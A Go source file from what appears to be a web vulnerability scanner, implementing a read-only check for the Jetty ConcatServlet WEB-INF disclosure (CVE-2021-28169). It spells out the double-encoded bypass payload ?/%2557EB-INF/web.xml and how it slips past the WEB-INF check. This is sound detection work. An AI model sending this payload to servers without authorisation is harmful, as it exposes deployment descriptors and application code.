package apps

import (
	"context"
	"net/http"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/htmlx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(JettyConcat{}) }

const ruleJettyConcat = "app.jetty.cve-2021-28169"

// JettyConcat checks Eclipse Jetty's ConcatServlet for CVE-2021-28169
// (9.4.40 and earlier, 10.0.0 to 10.0.2, 11.0.0 to 11.0.2): it decodes the
// files it joins twice, so ?/%2557EB-INF/web.xml (WEB-INF, the W encoded
// twice) slips past its WEB-INF check, serving the deployment descriptor
// (and the application's classes and libraries the same way).
//
// On Jetty, for the concatenation URLs the site's pages use (a path then
// ?/a.css&/b.css), it confirms ?/WEB-INF/web.xml is refused, then asks for
// ?/%2557EB-INF/web.xml: a deployment descriptor (<web-app) is the
// finding. Reads only. Validated on 9.4.40 and 9.4.43 in
// test/labs/jetty-concat.
type JettyConcat struct{}

func (JettyConcat) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.jetty-concat",
		Name: "Jetty ConcatServlet WEB-INF disclosure (CVE-2021-28169)",
		Description: "On Jetty, asks the site's ConcatServlet URLs for ?/%2557EB-INF/web.xml, after ?/WEB-INF/web.xml " +
			"is refused: the deployment descriptor means WEB-INF can be read. Reads only.",
		Phase: engine.PhaseActive,
		Affects: []engine.Affected{{Product: "jetty", Versions: []string{
			"<=9.4.40", "10.0.0 - 10.0.2", "11.0.0 - 11.0.2"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "jetty", "java", "disclosure"},
		Rules:         []string{ruleJettyConcat},
	}
}

func (JettyConcat) Run(ctx context.Context, env *engine.Env) error {
	jetty := false
	concat := map[string]bool{}
	for _, ex := range pages(env) {
		if strings.HasPrefix(ex.Response.Header.Get("Server"), "Jetty") {
			jetty = true
		}
		if !isHTML(ex) {
			continue
		}
		for _, r := range htmlx.Resources(ex.Request.URL, ex.Body) {
			// ConcatServlet's URLs: /static?/css/a.css&/css/b.css.
			if r.URL != nil && r.URL.Host == env.Target.Host && strings.HasPrefix(r.URL.RawQuery, "/") && len(concat) < 3 {
				concat[r.URL.Path] = true
			}
		}
	}
	if !jetty {
		return nil
	}
	for p := range concat {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		get := func(q string) []byte {
			req, err := rawRequest(ctx, env, http.MethodGet, p+"?"+q, "")
			if err != nil {
				return nil
			}
			ex, err := env.HTTP.Do(req)
			if err != nil || ex.Response.StatusCode != http.StatusOK {
				return nil
			}
			return ex.Body
		}
		if isWebXML(get("/WEB-INF/web.xml")) {
			continue // served anyway: not a bypass
		}
		req, err := rawRequest(ctx, env, http.MethodGet, p+"?/%2557EB-INF/web.xml", "")
		if err != nil {
			return nil
		}
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK || !isWebXML(ex.Body) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = p + "?/%2557EB-INF/web.xml"
		ev.Highlight = "<web-app"
		ev.Data = map[string]string{"servlet": p, "shown": "ConcatServlet served WEB-INF/web.xml with the W encoded twice; " +
			"asked plainly, it refused"}
		env.Emit(finding.Finding{RuleID: ruleJettyConcat, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: env.Target.Scheme + "://" + env.Target.Host + p, Method: http.MethodGet,
				Parameter: "query", ParameterIn: "query"},
			Evidence: ev})
		return nil
	}
	return nil
}
